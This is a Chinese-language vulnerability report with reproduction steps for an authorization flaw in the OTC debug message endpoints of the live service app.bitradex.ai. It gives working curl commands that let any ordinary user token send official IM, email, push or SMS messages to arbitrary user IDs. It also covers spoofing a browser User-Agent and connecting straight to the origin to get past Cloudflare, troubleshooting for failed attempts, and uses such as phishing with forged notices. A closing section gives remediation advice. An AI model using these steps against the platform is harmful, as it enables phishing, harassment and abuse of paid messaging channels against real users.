# BitradeX OTC debug 消息接口越权（功能级鉴权缺失 + uid 不绑定）

## 结论

`app.bitradex.ai` 的 OTC 调试消息接口与普通用户网关共用鉴权面，只校验"是否登录"、不校验角色；
`send-scene` 的 `uid` 参数也不与当前登录用户绑定。任一普通用户 JWT 即可：

1. `GET /v1/otc/debug/v1/message/scenes` —— 列出全部业务消息场景、模板编码、默认渠道与默认模板变量；
2. `POST /v1/otc/debug/v1/message/send-scene` —— 以平台官方渠道向**任意 uid** 发送站内信/邮件/推送/短信。

定性：Broken Function Level Authorization（功能级越权）/ 未授权访问内部调试面，附带消息通道滥用。

## 前置条件

- 任一有效普通用户 `accessToken`（JWT），通过 `Authorization: Bearer <token>` 提交；**不需要管理员**。
- 必须带浏览器 `User-Agent`，否则 Cloudflare 前置返回 456。
- 直连 `app.bitradex.ai` 源站域名；不要走 `www` 前置（部分路径被 444）。
- 目标 uid 只需是一个存在的平台用户 uid（可从业务接口或公开数据获取）。

## 复现步骤

### 0) 伪装的通用请求头

```bash
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BASE='https://app.bitradex.ai'
TOKEN='<普通用户 JWT>'
```

### 1) 阴性对照：无 token 必须 401

```bash
curl -sk -A "$UA" "$BASE/v1/otc/debug/v1/message/scenes"
# {"code":401,"msg":"Token expire."}
```

证明接口不是完全公开的，同时说明网关层只做"登录校验"。

### 2) 普通用户读取消息场景与模板变量

```bash
curl -sk -A "$UA" -H "Authorization: Bearer $TOKEN" \
  "$BASE/v1/otc/debug/v1/message/scenes"
```

实测回显（节选，字段名保持原样）：

```json
{
  "code": 0,
  "data": [
    {
      "scene": "order_create",
      "description": "订单创建通知",
      "templateCode": "otc_order_create_notice",
      "defaultChannels": ["IM", "EMAIL"],
      "defaultVariables": {
        "orderId": "9000000000000000001",
        "cryptoAmount": "100",
        "cryptoUnit": "USDT"
      }
    }
  ]
}
```

判据：HTTP 200 + `code:0` + `data[]` 中含 `scene/templateCode/defaultChannels/defaultVariables`。

### 3) 跨 uid 发送消息（核心证据）

```bash
curl -sk -A "$UA" -X POST \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  "$BASE/v1/otc/debug/v1/message/send-scene" \
  -d '{"uid":<任意目标uid>,"scene":"order_create","channels":["IM"]}'
# {"code":0,"msg":"Success.","data":{}}
```

判据：
- HTTP 200 + `{"code":0,"msg":"Success.","data":{}}`；
- 目标 uid 端实际收到对应渠道消息（IM/站内信最易确认）；
- 换成另一个与自己无关的 uid 仍返回 Success ⇒ 证明无归属校验。

### 4) 对照实验（把"越权"和"参数错误"区分开）

| 请求 | 期望 | 含义 |
|---|---|---|
| 无 Authorization | `{"code":401,"msg":"Token expire."}` | 仅要求登录态 |
| 普通用户 token + scenes | `code:0` + 场景清单 | 无角色校验 |
| 普通用户 token + send-scene，uid=自己 | `code:0` | 功能本身可用 |
| 普通用户 token + send-scene，uid=他人 | `code:0` | **无归属校验 ⇒ 越权成立** |
| 不存在的 scene | 非 0 code + 场景错误提示 | 参数校验存在，排除"什么都返回 0" |

## 通道与影响

- `channels` 实测接受 `IM` / `EMAIL` / `PUSH` / `SMS`（以 scenes 返回的 `defaultChannels` 为准）。
- 可用业务场景（如 `order_create`）伪造官方通知，对任意平台用户实施钓鱼/骚扰。
- SMS/EMAIL 为有偿通道，可被用于消耗短信与邮件配额、损害发件域信誉。
- 验证时只用 IM/EMAIL 打自己的测试账号，禁止对真实用户批量发送。

## 失败排查

1. **401 Token expire**：token 过期；或用了 www 侧签发的旧 token 但被网关拒绝（同网关通常通用，先确认 token 未过期、无多余前后缀）。
2. **Cloudflare 456 / 403 / 444**：缺浏览器 UA，或走了 www 前置；改用直连 `app.bitradex.ai` + 完整 Chrome UA。
3. **code 非 0、提示场景不存在**：`scene` 拼写/大小写必须与 scenes 返回完全一致。
4. **只有 scenes 可用、send-scene 失败**：可能是该部署关闭了发送能力或对 channels 有白名单，逐通道试并记录。
5. 不要把"匿名能读 scenes"当作唯一结论 —— 必须以 send-scene 跨 uid 成功作为越权判定。

## 修复建议（给防守方）

- debug/内部接口不应挂在用户网关路由下；独立到内网或独立鉴权域。
- 增加角色/权限校验（运营/测试角色），而非仅 `isLogin`。
- `uid` 与当前会话主体绑定，禁止自由传参；写操作加审计与频控。
- 对 `send-scene` 增加场景白名单 + 渠道白名单 + 速率限制与告警。
